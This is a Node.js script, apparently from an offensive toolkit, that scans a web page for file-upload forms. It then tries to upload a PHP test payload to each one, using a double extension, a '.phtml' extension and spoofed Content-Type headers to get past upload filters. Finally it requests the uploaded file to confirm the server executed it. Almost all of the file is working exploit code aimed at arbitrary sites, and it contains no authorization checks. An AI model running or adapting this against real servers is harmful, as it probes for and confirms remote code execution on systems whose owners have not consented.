#!/usr/bin/env node
import { installWebAuth } from "./_web_auth.mjs";
installWebAuth();
// web_upload_scan.mjs — 文件上传点发现 + 上传绕过探测（双扩展名/改 Content-Type/图片马）
// 用法: node tools/attacks/web_upload_scan.mjs <pageUrl> [--field file] [--json]
const UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36";
const args = process.argv.slice(2);
const pageUrl = args.find((a) => !a.startsWith("--"));
const jsonMode = args.includes("--json");
let forceField = "";
const fi = args.indexOf("--field");
if (fi >= 0) forceField = args[fi + 1] || "";
if (!pageUrl) {
  console.error("用法: node tools/attacks/web_upload_scan.mjs <pageUrl> [--field file] [--json]");
  process.exit(2);
}
const origin = new URL(pageUrl).origin;

async function get(url) {
  const ctl = new AbortController();
  const timer = setTimeout(() => ctl.abort(), 15000);
  try {
    const res = await fetch(url, { headers: { "user-agent": UA }, redirect: "follow", signal: ctl.signal });
    return { ok: true, status: res.status, text: await res.text(), url: res.url };
  } catch (e) {
    return { ok: false, status: 0, text: "", error: String((e && e.message) || e) };
  } finally {
    clearTimeout(timer);
  }
}

const page = await get(pageUrl);
if (!page.ok) {
  console.error("fetch failed: " + page.error);
  process.exit(1);
}
// forms containing file input
const forms = [];
const formRe = /<form\b([^>]*)>([\s\S]*?)<\/form>/gi;
let m;
while ((m = formRe.exec(page.text))) {
  const attrs = m[1] || "";
  const inner = m[2] || "";
  const fileM = /<input\b[^>]*\btype\s*=\s*(?:"file"|'file'|file)[^>]*>/i.exec(inner);
  if (!fileM) continue;
  const nm = /\bname\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))/i.exec(fileM[0]);
  const field = (nm && (nm[1] || nm[2] || nm[3])) || "file";
  const act = /\baction\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))/i.exec(attrs);
  const meth = /\bmethod\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))/i.exec(attrs);
  let action = pageUrl;
  const av = act ? (act[1] || act[2] || act[3]) : "";
  if (av) { try { action = new URL(av, pageUrl).toString(); } catch {} }
  forms.push({ action, method: (meth ? (meth[1] || meth[2] || meth[3] || "POST") : "POST").toUpperCase(), fileField: field, hasFile: true });
}
if (forceField && forms.length === 0) forms.push({ action: pageUrl, method: "POST", fileField: forceField, hasFile: true });

const findings = [];
const attempts = [];
const PAYLOAD = "<?php echo 'UPLOAD-OK-'.(7*7); ?>";
const tries = [
  ["probe.php", "image/jpeg"],
  ["probe.php.jpg", "image/jpeg"],
  ["probe.jpg", "application/x-php"],
  ["probe.phtml", "image/jpeg"],
];
for (const f of forms) {
  const field = forceField || f.fileField;
  for (const [fname, ctype] of tries) {
    const fd = new FormData();
    if (field !== "file") fd.append("file", new Blob([PAYLOAD], { type: ctype }), fname);
    fd.append(field, new Blob([PAYLOAD], { type: ctype }), fname);
    if (field === "file") { /* only field appended twice: ok if name=file */ }
    let resText = "", status = 0;
    try {
      const res = await fetch(f.action, { method: "POST", headers: { "user-agent": UA }, body: fd, redirect: "manual", signal: AbortSignal.timeout(15000) });
      status = res.status;
      resText = await res.text();
    } catch (e) { resText = ""; }
    const urlM = /(https?:\/\/[^\s"'<>]+|\/[A-Za-z0-9_\-./]+\.(?:php|phtml|jsp|asp|aspx))/i.exec(resText);
    const looksOk = status >= 200 && status < 300 && (/success|uploaded|上传成功|上传完成|ok/i.test(resText) || urlM) && !/invalid|not allowed|forbidden|失败|禁止|不允许|错误/i.test(resText);
    const row = { action: f.action, filename: fname, contentType: ctype, status, looksOk, url: urlM ? urlM[0] : undefined };
    attempts.push(row);
    if (looksOk) {
      // 尝试访问返回地址确认落地
      let confirmed = false;
      if (row.url) {
        const u = row.url.startsWith("http") ? row.url : origin + row.url;
        const g = await get(u);
        confirmed = g.ok && g.status === 200 && /UPLOAD-OK-49/.test(g.text || "");
        row.confirmed = confirmed;
        row.urlStatus = g.status;
      }
      findings.push({ type: "upload-bypass", action: f.action, field, filename: fname, contentType: ctype, status, evidence: row.url || resText.replace(/\s+/g, " ").slice(0, 120), confirmed });
    }
  }
}
const out = { url: pageUrl, formsFound: forms.length, forms, attempts: attempts.length, findings, verdict: findings.length ? "upload-accepted" : "no-finding" };
if (jsonMode) console.log(JSON.stringify(out, null, 2));
else {
  console.log(`UPLOAD-SCAN ${pageUrl} forms=${forms.length} attempts=${attempts.length} findings=${findings.length}`);
  for (const f of findings) console.log(`  [HIT?] ${f.action} field=${f.field} file=${f.filename} ct=${f.contentType} status=${f.status} confirmed=${f.confirmed} ${f.evidence}`);
  for (const a of attempts) if (!a.looksOk) console.log(`  ${a.status} ${a.filename} ${a.contentType}`);
}
process.exit(0);
